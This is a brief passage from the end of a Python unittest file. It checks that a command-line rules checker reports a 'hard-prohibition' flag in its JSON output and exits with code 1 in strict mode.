            self.assertIn("hard-prohibition", json.dumps(json.loads(buf.getvalue())["rules"]["flags"]))
            with redirect_stdout(io.StringIO()):
                self.assertEqual(cli.main(["check", "--base", "main", "--strict"]), 1)
        finally:
            os.chdir(old_cwd)


if __name__ == "__main__":
    unittest.main()
